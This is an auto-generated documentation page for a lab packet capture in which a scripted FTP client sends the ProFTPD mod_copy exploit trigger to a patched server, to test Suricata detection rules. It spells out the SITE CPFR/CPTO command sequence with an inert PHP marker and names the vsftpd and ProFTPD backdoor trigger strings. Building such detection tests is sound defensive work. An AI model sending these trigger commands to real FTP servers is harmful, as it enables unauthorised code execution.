# attack-modcopy.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:59:03Z; regenerate with: cyberlab doc <lab> attack-modcopy.pcap -->

Proftpd_modcopy_exec: SITE CPFR /proc/self/cmdline, SITE CPTO /tmp/.<?php ...?> ; rule 1092332 fires.

| | |
|---|---|
| Mission | command markers of the Metasploit FTP remote-code-execution modules (vsftpd 2.3.4 backdoor, ProFTPD 1.3.3c backdoor, ProFTPD mod_copy) against a real FTP server, and a normal FTP session |
| Standards | [T1210](https://attack.mitre.org/techniques/T1210/), [CVE-2011-2523](https://nvd.nist.gov/vuln/detail/CVE-2011-2523), [CVE-2015-3306](https://nvd.nist.gov/vuln/detail/CVE-2015-3306) |
| Lab | `t1210-ftp` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:55:44Z |
| Frames | 19 (ether, pcap) |
| Duration | 0.001560 seconds (first packet 2026-12-05 20:55:40.083650 UTC) |
| Size | 1940 bytes |
| SHA-256 | `5c26568e255c2d362a3e6e23f55bf377a830813ebf2768f36da7ee986e964f12` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.28.0.2`** (lab service `generator`, `python:3.12-slim`) attacks **Victim `172.28.0.1`** (lab service `victim`, built from `victim-image/`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.28.0.2<br/>service generator<br/>python:3.12-slim"]
    n1["Victim<br/>172.28.0.1<br/>service victim<br/>built from victim-image/"]
  end
  n1 -- "10 frames" --> n0
  n0 -- "9 frames" --> n1
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.28.0.2` | `7e:8a:1d:a3:25:af` | `generator` (`python:3.12-slim`) | 9 | 10 | Docker, while the lab ran |
| Victim | `172.28.0.1` | `12:99:0f:9b:c3:ec` | `victim` (built from `victim-image/`) | 10 | 9 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1210](https://attack.mitre.org/techniques/T1210/) | Exploitation of Remote Services (attack.mitre.org) |
| Vulnerability (CVE) | [CVE-2011-2523](https://nvd.nist.gov/vuln/detail/CVE-2011-2523) | (vsftpd 2.3.4 backdoor, cve.org) |
| Vulnerability (CVE) | [CVE-2015-3306](https://nvd.nist.gov/vuln/detail/CVE-2015-3306) | (ProFTPD mod_copy, cve.org) |
| Other | — | ProFTPD 1.3.3c backdoor — no CVE (Metasploit module references) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** rapid7/metasploit-framework modules/exploits/unix/ftp/vsftpd_234_backdoor.rb, proftpd_133c_backdoor.rb, proftpd_modcopy_exec.rb → a stdlib ftplib client sends each module's trigger command (inert PHP marker instead of the module's web shell); the server is a current, patched ProFTPD, so nothing is exploited

## What it contains

- **Protocol:** FTP over TCP 21
- **Made for:** suricata-rule-generator (issue #91 batch 2, writer suricata-G3): test_rule.sh for rules 1092330-1092332
- **Mission scope:** FTP control-channel triggers of Metasploit's unix/ftp RCE exploits, for Suricata rules 1092330, 1092331, 1092332
- **Requested:** 2026-12-05: suricata-G3 request → attack-vsftpd.pcap, attack-proftpd.pcap, attack-modcopy.pcap, benign.pcap

### Exchange

12 of 19 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.28.0.2
  participant p1 as Victim<br/>172.28.0.1
  p0->>p1: [1] 0.000 s TCP 55848 → 21 [SYN]
  p1-->>p0: [4] 0.001 s FTP Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
  p0->>p1: [6] 0.001 s FTP Request: SITE CPFR /proc/self/cmdline
  p1-->>p0: [8] 0.001 s FTP Response: 500 'SITE CPFR' not understood
  p0->>p1: [9] 0.001 s FTP Request: SITE CPTO /tmp/.#lt;?php echo 'lab-marker'#59;?#gt;
  p1-->>p0: [10] 0.001 s FTP Response: 500 'SITE CPTO' not understood
  p0->>p1: [11] 0.001 s FTP Request: SITE CPFR /tmp/.#lt;?php echo 'lab-marker'#59;?#gt;
  p1-->>p0: [12] 0.001 s FTP Response: 500 'SITE CPFR' not understood
  p0->>p1: [13] 0.001 s FTP Request: SITE CPTO /var/www/html/lab.php
  p1-->>p0: [14] 0.001 s FTP Response: 500 'SITE CPTO' not understood
  p0->>p1: [15] 0.001 s FTP Request: QUIT
  p1-->>p0: [16] 0.001 s FTP Response: 221 Goodbye.
  Note over p0,p1: 7 more frame(s) not drawn, 7 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.001 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.001"]
  y-axis "frames"
  bar [5, 14]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "FTP" : 11
  "TCP" : 8
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:19 bytes:1612
  ip                                     frames:19 bytes:1612
    tcp                                  frames:19 bytes:1612
      ftp                                frames:11 bytes:1068
        ftp.current-working-directory    frames:11 bytes:1068
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                10 853 bytes       9 759 bytes      19 1612 bytes     0.000000000         0.0016
```

Packets (`tshark -n -r attack-modcopy.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   TCP 74 55848 → 21 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=707317567 TSecr=0 WS=1024
    2   0.000016   172.28.0.1 → 172.28.0.2   TCP 74 21 → 55848 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4291467231 TSecr=707317567 WS=1024
    3   0.000026   172.28.0.2 → 172.28.0.1   TCP 66 55848 → 21 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=707317567 TSecr=4291467231
    4   0.000906   172.28.0.1 → 172.28.0.2   FTP 109 Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
    5   0.000933   172.28.0.2 → 172.28.0.1   TCP 66 55848 → 21 [ACK] Seq=1 Ack=44 Win=64512 Len=0 TSval=707317568 TSecr=4291467232
    6   0.001000   172.28.0.2 → 172.28.0.1   FTP 96 Request: SITE CPFR /proc/self/cmdline
    7   0.001009   172.28.0.1 → 172.28.0.2   TCP 66 21 → 55848 [ACK] Seq=44 Ack=31 Win=65536 Len=0 TSval=4291467232 TSecr=707317568
    8   0.001053   172.28.0.1 → 172.28.0.2   FTP 98 Response: 500 'SITE CPFR' not understood
    9   0.001124   172.28.0.2 → 172.28.0.1   FTP 110 Request: SITE CPTO /tmp/.<?php echo 'lab-marker';?>
   10   0.001218   172.28.0.1 → 172.28.0.2   FTP 98 Response: 500 'SITE CPTO' not understood
   11   0.001266   172.28.0.2 → 172.28.0.1   FTP 110 Request: SITE CPFR /tmp/.<?php echo 'lab-marker';?>
   12   0.001310   172.28.0.1 → 172.28.0.2   FTP 98 Response: 500 'SITE CPFR' not understood
   13   0.001376   172.28.0.2 → 172.28.0.1   FTP 99 Request: SITE CPTO /var/www/html/lab.php
   14   0.001404   172.28.0.1 → 172.28.0.2   FTP 98 Response: 500 'SITE CPTO' not understood
   15   0.001442   172.28.0.2 → 172.28.0.1   FTP 72 Request: QUIT
   16   0.001479   172.28.0.1 → 172.28.0.2   FTP 80 Response: 221 Goodbye.
   17   0.001507   172.28.0.1 → 172.28.0.2   TCP 66 21 → 55848 [FIN, ACK] Seq=186 Ack=158 Win=65536 Len=0 TSval=4291467232 TSecr=707317568
   18   0.001551   172.28.0.2 → 172.28.0.1   TCP 66 55848 → 21 [FIN, ACK] Seq=158 Ack=187 Win=64512 Len=0 TSval=707317568 TSecr=4291467232
   19   0.001560   172.28.0.1 → 172.28.0.2   TCP 66 21 → 55848 [ACK] Seq=187 Ack=159 Win=65536 Len=0 TSval=4291467232 TSecr=707317568
```

</details>

## Mechanism: Metasploit FTP RCE triggers (vsftpd 2.3.4 backdoor CVE-2011-2523, ProFTPD 1.3.3c backdoor, ProFTPD mod_copy CVE-2015-3306)

**Who is who:** the attacker is the lab's `generator` service, a stdlib ftplib client sending the modules' trigger commands; the victim is the `victim` service, a patched ProFTPD. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as generator (Metasploit-style client)
  participant V as victim (ProFTPD)
  V-->>A: 220 banner
  A->>V: USER <rand>:)   (vsftpd 2.3.4 backdoor would open a shell on 6200)
  A->>V: HELP ACIDBITCHEZ (ProFTPD 1.3.3c backdoor would spawn a root shell)
  A->>V: SITE CPFR /proc/self/cmdline, SITE CPTO /tmp/.<?php ...?> (mod_copy writes a PHP file)
  V-->>A: replies (patched server: nothing happens)
```

Each module triggers its vulnerability with one recognisable control-channel command: a user name ending in ":)" (vsftpd 2.3.4 backdoor), the literal "HELP ACIDBITCHEZ" (ProFTPD 1.3.3c tarball backdoor), and unauthenticated SITE CPFR/CPTO copying /proc/self/cmdline into a file named after PHP code (mod_copy). A detector keys on those command lines; normal clients never send them. The lab sends the commands to a real but patched server; the PHP text is an inert marker.

### In this trace

```mermaid
sequenceDiagram
  participant A as generator
  participant V as victim
  A->>V: SITE CPFR /proc/self/cmdline, SITE CPTO /tmp/.<?php ... ?>, SITE CPFR /tmp/.<?php ... ?>, SITE CPTO /var/www/html/lab.php
```

Rule 1092332 fires. Lab capture.

### References

- [vsftpd_234_backdoor.rb](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/ftp/vsftpd_234_backdoor.rb) — USER ending in ":)"
- [proftpd_133c_backdoor.rb](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/ftp/proftpd_133c_backdoor.rb) — HELP ACIDBITCHEZ
- [proftpd_modcopy_exec.rb](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/ftp/proftpd_modcopy_exec.rb) — SITE CPFR/CPTO
- [CVE-2011-2523](https://www.cve.org/CVERecord?id=CVE-2011-2523) — vsftpd 2.3.4 backdoor
- [CVE-2015-3306](https://www.cve.org/CVERecord?id=CVE-2015-3306) — ProFTPD mod_copy
- [T1210](https://attack.mitre.org/techniques/T1210/) — Exploitation of Remote Services

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "ftp.request.command == \"SITE\" && ftp.request.arg contains \"CPFR /proc/self/\"", "min": 1, "claim": "proftpd_modcopy_exec.rb: SITE CPFR /proc/self/cmdline"},
  {"filter": "ftp.request.command == \"SITE\" && ftp.request.arg contains \"CPTO\" && ftp.request.arg contains \"<?php\"", "min": 1, "claim": "proftpd_modcopy_exec.rb: SITE CPTO of a PHP marker"},
  {"filter": "ftp", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 19 frames (1..10000)
- PASS 'ftp.request.command == "SITE" && ftp.request.arg contains "CPFR /proc/self/"' matches 1 frame(s), expected 1..∞ [claim: proftpd_modcopy_exec.rb: SITE CPFR /proc/self/cmdline]
- PASS 'ftp.request.command == "SITE" && ftp.request.arg contains "CPTO" && ftp.request.arg contains "<?php"' matches 1 frame(s), expected 1..∞ [claim: proftpd_modcopy_exec.rb: SITE CPTO of a PHP marker]
- PASS 'ftp' matches 11 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack-modcopy"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack-modcopy.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/attack-modcopy.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — a real FTP server answers each command
- **Server/client:** ProFTPD (debian:12-slim proftpd-core, cyberlab ftp-bruteforce victim image); python:3.12-slim ftplib client
- **Command:** `cyberlab run <lab> attack-modcopy`
- **Environment:** `MODE=attack-modcopy`, `PCAP=attack-modcopy`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack-modcopy.pcap tcp port 21` (network of `service:victim`) |
| generator | `python:3.12-slim` | `python /lab/attack.py victim attack-modcopy` |
| victim | built from `victim-image/Dockerfile` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-t1210-ftp-victim:latest` | `sha256:3cd8965e6ba1` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `python:3.12-slim` | `sha256:ff710677e697` | `python@sha256:aa943ce411423c7582288f18707ff66eddcbaeb510502d747a72aeb34f30d159` | linux/arm64/v8 |
| base `debian:12-slim@sha256:734a72b3d6142a71993b4bc580ca01d8ca687f77a2c422d96a961d3376b179bc` | `` | — |  |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`attack.py`](../attack.py) | `53b985352a29c917…` | same |
| [`docker-compose.yml`](../docker-compose.yml) | `f958d26444d81c0e…` | same |
| [`victim-image/Dockerfile`](../victim-image/Dockerfile) | `61fde4b692a9538a…` | same |
| [`victim-image/proftpd.conf`](../victim-image/proftpd.conf) | `27a46edfff37b65a…` | same |

Generator output (last 5 lines of [`attack-modcopy.generator.log`](attack-modcopy.generator.log)):

```text
220 ProFTPD Server (lab ftp) [172.28.0.1]
SITE CPFR /proc/self/cmdline -> 500 'SITE CPFR' not understood
SITE CPTO /tmp/.<?php echo 'lab-marker';?> -> 500 'SITE CPTO' not understood
SITE CPFR /tmp/.<?php echo 'lab-marker';?> -> 500 'SITE CPFR' not understood
SITE CPTO /var/www/html/lab.php -> 500 'SITE CPTO' not understood
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`t1210-ftp`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack-modcopy` with the copy as `<lab-dir>`. It regenerates `out/attack-modcopy.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
